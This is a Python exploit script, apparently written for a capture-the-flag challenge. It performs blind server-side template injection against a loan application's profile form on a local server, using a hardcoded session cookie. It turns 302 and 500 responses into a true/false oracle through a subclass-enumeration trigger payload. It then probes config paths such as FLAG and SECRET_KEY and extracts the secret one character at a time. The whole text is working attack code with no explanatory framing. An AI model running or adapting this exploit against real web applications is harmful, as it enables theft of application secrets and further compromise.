import requests
import string
import sys

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

TRIGGER = "{{''.__class__.__mro__[1].__subclasses__()}}"

def check_500(payload):
    """Returns True if response is 500"""
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code == 500
    except Exception as e:
        print(f"[!] Error: {e}")
        return False

# INVERTED LOGIC: 
# If condition is TRUE -> safe output -> 302
# If condition is FALSE -> trigger -> 500
# So: 302 means MATCH, 500 means NO MATCH
def check_match(payload):
    """Returns True if the condition in payload is TRUE (302 response)"""
    return not check_500(payload)

# Verify inverted primitive
print("[*] Verifying inverted primitive...")
# True condition -> should be 302 -> check_match returns True
if not check_match("{% if 1==1 %}{{1}}{% endif %}"):
    print("[-] TRUE condition did not return 302")
    sys.exit(1)
print("[+] TRUE -> 302 (match)")

# False condition -> should be 500 -> check_match returns False  
if check_match("{% if 1==2 %}" + TRIGGER + "{% endif %}"):
    print("[-] FALSE condition did not return 500")
    sys.exit(1)
print("[+] FALSE -> 500 (no match)")
print("[+] Inverted primitive OK!")

# Find flag path
print("\n[*] Finding flag storage path...")
candidates = [
    "config.FLAG",
    "request.application.config.FLAG",
    "config.SECRET_KEY",
    "config.flag",
    "request.application.config.SECRET_KEY",
]

FLAG_PATH = None
for path in candidates:
    # Use inverted logic: if path exists (truthy) -> 302 -> check_match=True
    p = "{% if " + path + " %}{{1}}{% else %}" + TRIGGER + "{% endif %}"
    if check_match(p):
        print(f"  [+] {path} EXISTS")
        FLAG_PATH = path
        break
    else:
        print(f"  [-] {path} missing/falsy")

if not FLAG_PATH:
    print("[-] No flag path found")
    sys.exit(1)

print(f"\n[*] Using path: {FLAG_PATH}")

# Extract character by character with INVERTED logic
# Payload: {% if FLAG[pos]=='c' %}{{1}}{% else %}TRIGGER{% endif %}
# If char matches -> 302 -> check_match=True
# If char doesn't match -> 500 -> check_match=False
print("\n[*] Extracting flag (inverted logic: 302=match, 500=no match)...")
extracted = ""
charset = string.printable.strip()
MAX_LEN = 200

for pos in range(MAX_LEN):
    found_char = False
    for c in charset:
        if c in ("'", '"', '\\', '{', '}', '%'):
            continue
        
        p = "{% if " + FLAG_PATH + "[" + str(pos) + "] == '" + c + "' %}{{1}}{% else %}" + TRIGGER + "{% endif %}"
        if check_match(p):
            extracted += c
            print(f"  [{pos}] = '{c}' -> {extracted}")
            found_char = True
            break
    
    if not found_char:
        # Try special chars
        for c in ("'", '"', '\\', '{', '}', '%'):
            if c == "'":
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "\'" %}{{1}}{% else %}' + TRIGGER + '{% endif %}'
            elif c == '"':
                p = "{% if " + FLAG_PATH + "[" + str(pos) + '] == \'\\"\' %}{{1}}{% else %}' + TRIGGER + "{% endif %}"
            else:
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "' + c + '" %}{{1}}{% else %}' + TRIGGER + '{% endif %}'
            if check_match(p):
                extracted += c
                print(f"  [{pos}] = '{c}' (special) -> {extracted}")
                found_char = True
                break
        
        if not found_char:
            print(f"  [{pos}] No match -> end of string")
            break

print(f"\n[+] EXTRACTED: {extracted}")
print(f"[+] Length: {len(extracted)}")

# Verify full string
if len(extracted) > 3:
    safe = extracted.replace("'", "\\'")
    vp = "{% if " + FLAG_PATH + " == '" + safe + "' %}{{1}}{% else %}" + TRIGGER + "{% endif %}"
    if check_match(vp):
        print("[+] Full string verification PASSED")
    else:
        print("[-] Full string verification FAILED")

print("\n[*] Done")
